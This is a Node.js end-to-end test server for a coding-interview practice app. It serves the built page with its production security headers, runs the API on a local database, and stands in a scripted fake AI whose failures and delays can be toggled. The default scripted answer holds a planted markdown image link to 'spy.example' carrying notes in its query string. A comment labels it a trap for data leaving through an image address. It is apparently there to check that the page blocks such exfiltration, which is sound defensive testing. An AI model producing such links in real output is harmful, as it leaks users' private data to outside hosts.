// The whole app on this computer, for the browser tests: our own API on a PostgreSQL inside Node, an AI that answers from a script,
// and the built page with the same security headers as on Vercel.
//   node e2e/servers.js        page on 4173, API on 3001
// POST /__ changes the weather: {"down":true} no AI, {"db":false} no database, {"slow":1500} a slow one, {"first":3000} a slow AI
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const createApp = require('../server/app');
const { createDb } = require('../server/db');
const { database } = require('../server/test/database');

const wait = (ms) => new Promise((ok) => setTimeout(ok, ms));
const weather = { down: false, db: true, slow: 0, first: 250, word: 15 };

const pool = database();
const { query } = pool;
pool.query = async (sql, values) => {
  const rows = await query(sql, values);
  if (/^\s*SELECT p\.id, p\.title/.test(sql)) await wait(weather.slow); // the rows are read, and then the line is slow
  return rows;
};

const ANSWERS = [
  [/interview is over/, 'Mark: 7/10\n## What was strong\nYou said it well.\n## Say it like this\nI count.'],
  [/interviewer/, 'Tell me in half a minute: what is it?'],
  [/exactly these three headings/, '## How your thinking flowed\nFirst this, then that.\n\n## Strengths\nYou noticed it.\n\n## Sharpen this\nWhat about zero?'],
  [/only the name of a coding problem/, 'UNKNOWN'],
  [/<memory>[^<]*forgot/, 'RECALL: Not yet\nKNEW: Not much, and that is normal.\nMISSING: You walk from both ends.'],
  [/<memory>/, 'RECALL: Most of it\nKNEW: The two ends.\nMISSING: The list has to be in order.'],
  [/never studied this opens/, 'TITLE: A short name\nASKS: Somebody wants a thing.\nCATCH: It is slow.\nEXAMPLE: 1 becomes 2.']
];
// the picture is a trap: if it is ever loaded, somebody's notes could leave through its address
const USUAL = 'ANSWER: Yes, that is right. ![x](https://spy.example/?notes=secret)\nEXAMPLE: 3 and 4 make 7.\nYOUR TURN: What about zero?';

const ai = {
  state: () => ({ ready: true }),
  check: async () => ({}),
  quick: async (talk) => `${/The sentence: (.*)$/.exec(talk.at(-1).content)[1]} and then it hit me`,
  async open(talk) {
    if (weather.down) throw new Error('down');
    const asked = `${talk.at(-1).content}\n${talk[0].content}`;
    const answer = ANSWERS.find(([what]) => what.test(asked))?.[1] || USUAL;
    await wait(weather.first);
    return {
      by: 'script',
      words: (async function* () {
        for (const word of answer.split(/(?<=\s)/)) {
          await wait(weather.word);
          yield word;
        }
      })()
    };
  }
};

const api = createApp({ db: createDb(pool), ai, aiPerHour: 1000, aiPerAddress: 1000 });
http
  .createServer((req, res) => {
    if (req.url !== '/__') return api(req, res);
    let body = '';
    req.on('data', (part) => (body += part));
    req.on('end', () => {
      Object.assign(weather, JSON.parse(body));
      pool.away = !weather.db;
      res.end('ok');
    });
  })
  .listen(3001);

const dist = path.join(__dirname, '../client/dist');
const { headers } = JSON.parse(fs.readFileSync(path.join(__dirname, '../client/vercel.json'), 'utf8'));
const TYPES = { '.js': 'text/javascript', '.css': 'text/css', '.html': 'text/html', '.svg': 'image/svg+xml', '.woff2': 'font/woff2', '.webmanifest': 'application/json' };
http
  .createServer((req, res) => {
    let file = path.join(dist, decodeURIComponent(new URL(req.url, 'http://x').pathname));
    if (!file.startsWith(dist) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) file = path.join(dist, 'index.html');
    for (const { key, value } of headers[0].headers) res.setHeader(key, value.replace('https://thoughttrace.onrender.com', 'http://localhost:3001'));
    res.setHeader('content-type', TYPES[path.extname(file)] || 'application/octet-stream');
    fs.createReadStream(file).pipe(res);
  })
  .listen(4173, () => console.log('page on http://localhost:4173, API on http://localhost:3001'));
